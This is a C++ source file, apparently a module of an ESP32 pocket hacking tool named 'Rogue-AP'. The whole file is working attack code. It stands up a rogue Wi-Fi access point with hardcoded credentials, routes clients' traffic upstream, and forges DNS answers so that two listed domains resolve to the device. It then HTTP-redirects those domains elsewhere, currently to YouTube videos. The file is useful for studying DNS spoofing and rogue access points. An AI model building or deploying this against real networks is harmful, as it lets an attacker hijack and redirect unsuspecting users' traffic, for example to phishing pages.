#include "rogue_ap.h"

namespace rogue_ap_mod {

const char* AP_SSID  = "RN30HY";
const char* AP_PASS  = "1337ca75";
const char* STA_SSID = "RN30HY";
const char* STA_PASS = "1337ca75";
const IPAddress apIP(192, 168, 4, 1);
const IPAddress upstreamDNS(8, 8, 8, 8);


WebServer server(80);
WiFiUDP dnsUdp;
WiFiUDP upstreamUdp;

std::map<uint16_t, std::pair<IPAddress, uint16_t>> pending; // txid -> (client ip, port)

std::map<String, String> redirectMap = {
	{ "onlinefeestechnocrats.in", "https://www.youtube.com/shorts/_6HzLIJPH2A" },
	{ "technocratsplacements.ai",   "https://www.youtube.com/shorts/tGOISlnJl0E" },
};

String lookupRedirect(const String &domain) {
	for (auto &kv : redirectMap) {
		if (domain == kv.first || domain.endsWith("." + kv.first)) return kv.second;
	}
	return "";
}

String extractQName(uint8_t *buf, int len) {
	String name = "";
	int pos = 12;
	while (pos < len && buf[pos] != 0) {
		int labelLen = buf[pos];
		pos++;
		for (int i = 0; i < labelLen && pos < len; i++, pos++) name += (char)buf[pos];
		if (pos < len && buf[pos] != 0) name += ".";
	}
	return name;
}

// Reply with an A record pointing to apIP, reusing the query's header/question.
int buildSpoofResponse(uint8_t *buf, int len) {
	buf[2] |= 0x80; // QR = response
	buf[3] |= 0x80; // RA
	buf[7] = 1;     // ANCOUNT = 1
	int pos = len;
	buf[pos++] = 0xC0; buf[pos++] = 0x0C; // name ptr -> offset 12
	buf[pos++] = 0x00; buf[pos++] = 0x01; // TYPE A
	buf[pos++] = 0x00; buf[pos++] = 0x01; // CLASS IN
	buf[pos++] = 0; buf[pos++] = 0; buf[pos++] = 0; buf[pos++] = 30; // TTL
	buf[pos++] = 0x00; buf[pos++] = 0x04; // RDLENGTH
	buf[pos++] = apIP[0]; buf[pos++] = apIP[1];
	buf[pos++] = apIP[2]; buf[pos++] = apIP[3];
	return pos;
}

void handleRedirect() {
	String target = lookupRedirect(server.hostHeader());
	if (target == "") {
		server.send(404, "text/plain", "Not Found");
		return;
	}
	server.sendHeader("Location", target, true);
	server.send(302, "text/plain", "");
}

void begin(Adafruit_SSD1306 &display){
	display.clearDisplay();
	display.setTextSize(1);
	display.setTextColor(SSD1306_WHITE);
	display.setCursor(0, 0);
	display.println("Rogue-Access-Point");
	display.display();
	WiFi.mode(WIFI_AP_STA);
	WiFi.begin(STA_SSID, STA_PASS);
	unsigned long start = millis();
	while (WiFi.status() != WL_CONNECTED && millis() - start < 15000) {
		delay(250);
	}
	if (WiFi.status() != WL_CONNECTED) {
		display.println("[FAILED] Upstream WiFi");
		display.display();
		return;
	}
	display.println("[OK] Upstream WiFi");
	display.display();
	if (!WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0)) ||
			!WiFi.softAP(AP_SSID, AP_PASS, /*channel*/ 1, /*hidden*/ 0, /*max_conn*/ 1)){
 		display.println("[FAILED] Access-Point");
 		display.display();
 		return;
 	}
 	display.println("[OK] Access-Point");
 	display.display();

	esp_netif_t *ap_netif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
	if (esp_netif_napt_enable(ap_netif) != ESP_OK) {
		display.println("[FAILED] NAPT");
	} else {
		display.println("[OK] NAPT (routing)");
	}
	display.display();
	dnsUdp.begin(53);
	server.onNotFound(handleRedirect);
	server.begin();
	display.println("[OK] DNS + redirect");
	display.display();
}

void tick(Adafruit_SSD1306 &display, int delta, bool enter){
	server.handleClient();
	int len = dnsUdp.parsePacket();
	if (len >= 12) {
		static uint8_t buf[512];
		int n = dnsUdp.read(buf, sizeof(buf));
		IPAddress clientIP = dnsUdp.remoteIP();
		uint16_t clientPort = dnsUdp.remotePort();
		String qname = extractQName(buf, n);
		display.clearDisplay();
		display.setCursor(0, 0);
		display.printf("[DNS] %s\n", qname);
		display.display();


		if (lookupRedirect(qname) != "") {
			int replyLen = buildSpoofResponse(buf, n);
			dnsUdp.beginPacket(clientIP, clientPort);
			dnsUdp.write(buf, replyLen);
			dnsUdp.endPacket();
		} else {
			uint16_t txid = (buf[0] << 8) | buf[1];
			pending[txid] = { clientIP, clientPort };
			upstreamUdp.beginPacket(upstreamDNS, 53);
			upstreamUdp.write(buf, n);
			upstreamUdp.endPacket();
		}
	}

	int upLen = upstreamUdp.parsePacket();
	if (upLen >= 12) {
		static uint8_t upBuf[512];
		int n = upstreamUdp.read(upBuf, sizeof(upBuf));
		uint16_t txid = (upBuf[0] << 8) | upBuf[1];
		auto it = pending.find(txid);
		if (it != pending.end()) {
			dnsUdp.beginPacket(it->second.first, it->second.second);
			dnsUdp.write(upBuf, n);
			dnsUdp.endPacket();
			pending.erase(it);
		}
	}
}

void end(){
	server.stop();
	dnsUdp.stop();
	upstreamUdp.stop();
	pending.clear();
	WiFi.softAPdisconnect(true);
	WiFi.disconnect(true);
	WiFi.mode(WIFI_OFF);
	delay(100);
}

const Module rogue_ap = {
	"Rogue-AP",
	&::rogue_ap,
	rogue_ap_mod::begin,
	rogue_ap_mod::tick,
	rogue_ap_mod::end
};
}
